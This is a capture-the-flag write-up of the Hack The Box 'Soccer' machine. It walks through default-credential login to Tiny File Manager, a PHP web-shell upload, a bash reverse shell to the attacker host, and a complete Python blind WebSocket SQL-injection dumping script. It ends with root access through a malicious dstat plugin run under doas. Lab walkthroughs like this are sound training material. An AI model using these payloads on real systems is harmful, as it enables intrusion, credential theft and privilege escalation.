---
description: >-
  Soccer HackTheBox Easy Linux machine writeup covering web enumeration, Tiny
  File Manager default credentials, WebSocket SQL injection, SSH access, and
  dstat privilege escalation through doas.
icon: linux
---

# Soccer HackTheBox Writeup: Tiny File Manager, WebSocket SQLi and doas

{% embed url="https://app.hackthebox.com/machines/Soccer" %}

{% hint style="warning" %}
**Skills:**

* Web enumeration and content discovery
* Default-credential validation
* Blind WebSocket SQL injection
* Linux privilege escalation with `doas` and `dstat`
{% endhint %}

This walkthrough documents the Soccer machine in an authorized Hack The Box lab.

### Reconnaissance

#### Prepare the workspace

Create directories for scan results, discovered content, scripts, and exploits. Then verify reachability.

```bash
mkdir {nmap,content,script,exploit}

ping -c 1 10.129.15.77
```

<figure><img src="../../.gitbook/assets/image (3140).png" alt=""><figcaption></figcaption></figure>

#### Scan all TCP ports

Run a full TCP SYN scan and save the grepable output.

```bash
nmap -p- --open -sS -Pn --min-rate 5000 -vvvv 10.129.15.77 -oG allPorts
```

The scan exposes ports `22`, `80`, and `9091`.

> 22,80,9091

<figure><img src="../../.gitbook/assets/image (3141).png" alt=""><figcaption></figcaption></figure>

#### Identify services

Run default scripts and version detection against the discovered ports.

```bash
nmap -sCV -p22,80,9091 10.129.15.77 -oN targeted  
```

<figure><img src="../../.gitbook/assets/image (3142).png" alt=""><figcaption></figcaption></figure>

#### Configure local name resolution

Add the primary virtual host to `/etc/hosts`.

```bash
echo '10.129.15.77 soccer.htb' >> /etc/hosts
```

### Web enumeration

Directory fuzzing reveals a directory named `tiny`.

```bash
gobuster dir -w `fzf-wordlists` -u http://soccer.htb -t 100 
```

<figure><img src="../../.gitbook/assets/image (3143).png" alt=""><figcaption></figcaption></figure>

The directory exposes Tiny File Manager.

{% embed url="https://tinyfilemanager.github.io/" %}

<figure><img src="../../.gitbook/assets/image (3144).png" alt=""><figcaption></figcaption></figure>

#### Validate default credentials

Tiny File Manager uses these documented default credentials:

* admin:admin@123
* user:12345

<figure><img src="../../.gitbook/assets/image (3145).png" alt=""><figcaption></figcaption></figure>

Both credential pairs authenticate successfully.

Sign in as `admin` to access the file-management interface.

<figure><img src="../../.gitbook/assets/image (3146).png" alt=""><figcaption></figcaption></figure>

### Initial access

#### Upload a PHP command shell

Upload `cmd.php` with the following content through the file manager.

```bash
<?php if(isset($_REQUEST['cmd'])){ echo '<pre>'; $cmd = ($_REQUEST['cmd']); system($cmd); echo '</pre>'; die; }?>
```

```bash
http://10.10.15.2:8080/cmd.php
```

<figure><img src="../../.gitbook/assets/image (3148).png" alt=""><figcaption></figcaption></figure>

The uploaded file provides command execution.

<figure><img src="../../.gitbook/assets/image (3149).png" alt=""><figcaption></figcaption></figure>

Access the web shell at:

```bash
http://soccer.htb/tiny/uploads/cmd.php?cmd=id
```

<figure><img src="../../.gitbook/assets/image (3156).png" alt=""><figcaption></figcaption></figure>

#### Obtain a reverse shell

Start a listener on the attack host.

```bash
nc -nvlp 4444
```

Then execute the following Bash reverse shell through the web shell.

```bash
bash -c "bash -i >%26 /dev/tcp/10.10.15.2/4444 0>%261"
```

The listener receives a shell on the target.

<figure><img src="../../.gitbook/assets/image (3157).png" alt=""><figcaption></figcaption></figure>

#### Stabilize the shell

Upgrade the shell to an interactive TTY.

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Then press Ctrl+Z.
stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Application discovery

Local enumeration identifies a service on port `3000`.

<figure><img src="../../.gitbook/assets/image (3158).png" alt=""><figcaption></figcaption></figure>

The host configuration also identifies the `soc-player.soccer.htb` virtual host.

<figure><img src="../../.gitbook/assets/image (3169).png" alt=""><figcaption></figcaption></figure>

Create an account on the application. The resulting ticket in this example is `71831`.

<figure><img src="../../.gitbook/assets/image (3160).png" alt=""><figcaption></figcaption></figure>

Reviewing the page source shows a WebSocket connection to `soc-player.soccer.htb` on port `9091`.

<figure><img src="../../.gitbook/assets/image (3163).png" alt=""><figcaption></figcaption></figure>

### Blind WebSocket SQL injection

Test the ticket-validation endpoint through its WebSocket connection.

<figure><img src="../../.gitbook/assets/image (3170).png" alt=""><figcaption></figcaption></figure>

The endpoint is vulnerable to SQL injection. Boolean and `UNION` probes return `Ticket Exists`.

<pre class="language-bash"><code class="lang-bash"><strong>0 or 1=1-- -
</strong><strong>0 union select 1,2,3-- -
</strong></code></pre>

* Ticket Exists

<figure><img src="../../.gitbook/assets/image (3192).png" alt=""><figcaption></figcaption></figure>

The injection is blind. Use a Python script to enumerate the database through the Boolean response.

```python
import websocket
import json
import time
import sys

URL = "ws://soc-player.soccer.htb:9001/"

def query(payload, retries=5):
    for i in range(retries):
        try:
            ws = websocket.create_connection(URL, timeout=5)
            ws.send(json.dumps({"id": payload}))
            resp = ws.recv()
            ws.close()
            return "Ticket Exists" in resp
        except Exception:
            time.sleep(0.1)
            continue
    return None

def extract_string(query_sql, max_len=100, is_count=False):
    result = ""
    # Use a shorter extraction length for COUNT results.
    limit = 3 if is_count else max_len
    
    for i in range(1, limit + 1):
        check_payload = f"1/**/or/**/ORD(SUBSTR(({query_sql}),{i},1))>0-- -"
        
        res = query(check_payload)
        if res is None:
            print(f"\n[!] Connection lost on payload: {check_payload}")
            sys.exit(1)
            
        if not res:
            break
            
        lo, hi = 32, 126
        while lo < hi:
            mid = (lo + hi) // 2
            payload = f"1/**/or/**/ORD(SUBSTR(({query_sql}),{i},1))>{mid}-- -"
            res = query(payload)
            
            if res is None:
                sys.exit(f"\n[!] Connection lost on payload: {payload}")
                
            if res:
                lo = mid + 1
            else:
                hi = mid
                
        result += chr(lo)
        print(f"\r[*] Extracting: {result}", end="", flush=True)
    print()
    return result

if __name__ == "__main__":
    print("[*] Starting Blind SQLi Extraction...")
    
    # 1. Database name
    db_name = extract_string("SELECT/**/schema()")
    print(f"[+] Database: {db_name}")

    # 2. Tables
    print("[*] Finding tables...")
    table_query = f"SELECT/**/table_name/**/FROM/**/information_schema.tables/**/WHERE/**/table_schema='{db_name}'/**/LIMIT/**/0,1"
    table_name = extract_string(table_query)
    print(f"[+] Table: {table_name}")

    # 3. Columns
    print(f"[*] Finding columns for {table_name}...")
    columns = []
    for i in range(10): # Assume a maximum of 10 columns.
        col_query = f"SELECT/**/column_name/**/FROM/**/information_schema.columns/**/WHERE/**/table_schema='{db_name}'/**/AND/**/table_name='{table_name}'/**/LIMIT/**/{i},1"
        col = extract_string(col_query, max_len=30) # Column names are usually short.
        
        if not col:
            break
        columns.append(col)
        print(f"[+] Column {i+1}: {col}")

    # 4. Dump data after counting rows.
    print("[*] Counting rows in table...")
    count_query = f"SELECT/**/COUNT(*)/**/FROM/**/{table_name}"
    num_rows_str = extract_string(count_query, max_len=3, is_count=True)
    num_rows = int(num_rows_str) if num_rows_str.isdigit() else 0
    print(f"[+] Total rows: {num_rows}")

    if num_rows > 0:
        print(f"[*] Dumping data from {table_name} ({', '.join(columns)})...")
        # Join columns with a separator.
        cols_joined = ",'::',".join(columns)
        
        for row_idx in range(num_rows):
            # Extract the complete concatenated row.
            row_query = f"SELECT/**/CONCAT_WS('::',{cols_joined})/**/FROM/**/{table_name}/**/LIMIT/**/{row_idx},1"
            row_data = extract_string(row_query, max_len=150)
            print(f"[+] ROW {row_idx}: {row_data}")

    print("\n[*] Extraction complete.")
```

The script identifies the database, table, columns, and account record:

> \[_] Starting Blind SQLi Extraction..._\
> _\[_] Extracting: soccer\_db\
> \[+] Database: soccer\_db\
> \[_] Finding tables..._\
> _\[_] Extracting: accounts\
> \[+] Table: accounts\
> \[_] Finding columns for accounts..._\
> _\[_] Extracting: id\
> \[+] Column 1: id\
> \[_] Extracting: email_\
> _\[+] Column 2: email_\
> _\[_] Extracting: username\
> \[+] Column 3: username\
> \[\*] Extracting: password\
> \[+] Column 4: password
>
> \[_] Counting rows in table..._\
> _\[_] Extracting: 1\
> \[+] Total rows: 1\
> \[_] Dumping data from accounts (id, email, username, password)..._\
> _\[_] Extracting: 1324::::::player@player.htb::::::player::::::PlayerOftheMatch2022\
> \[+] ROW 0: 1324::::::player@player.htb::::::player::::::PlayerOftheMatch2022
>
> \[\*] Extraction complete.

<figure><img src="../../.gitbook/assets/image (3193).png" alt=""><figcaption></figcaption></figure>

The database exposes credentials for `player`. Authenticate over SSH with `PlayerOftheMatch2022`.

```bash
ssh player@soccer.htb
```

<figure><img src="../../.gitbook/assets/image (3194).png" alt=""><figcaption></figcaption></figure>

### Privilege escalation

#### Investigate privileged binaries

Enumerate SUID binaries:

```bash
find / -perm -4000 -type f 2>/dev/null
```

A `doas` binary is present and deserves investigation.

<figure><img src="../../.gitbook/assets/image (3218).png" alt=""><figcaption></figcaption></figure>

Locate its configuration file:

```bash
find / -type f -name "doas.conf" 2>/dev/null
```

The configuration is located at:

* /usr/local/etc/doas.conf

It contains the following rule:

```bash
permit nopass player as root cmd /usr/bin/dstat
```

<figure><img src="../../.gitbook/assets/image (3220).png" alt=""><figcaption></figcaption></figure>

The allowed `dstat` binary can load Python extensions.

{% embed url="https://morgan-bin-bash.gitbook.io/linux-privilege-escalation/sudo-dstat-privilege-escalation" %}

Create `/usr/local/share/dstat/dstat_exploit.py` with the following content:

```python
import os

os.system('chmod +s /usr/bin/bash')
```

Verify that `dstat` detects the extension:

```bash
/usr/local/bin/doas /usr/bin/dstat --list | grep exploit
```

<figure><img src="../../.gitbook/assets/image (3223).png" alt=""><figcaption></figcaption></figure>

Execute the plugin through `doas`:

```bash
/usr/local/bin/doas /usr/bin/dstat --exploit

ls -l /bin/bash
```

`bash` now has the SUID bit set.

<figure><img src="../../.gitbook/assets/image (3224).png" alt=""><figcaption></figcaption></figure>

Start a privileged Bash shell:

```bash
/bin/bash -p
```

<figure><img src="../../.gitbook/assets/image (3227).png" alt=""><figcaption></figcaption></figure>

The shell runs with root privileges, completing the machine.
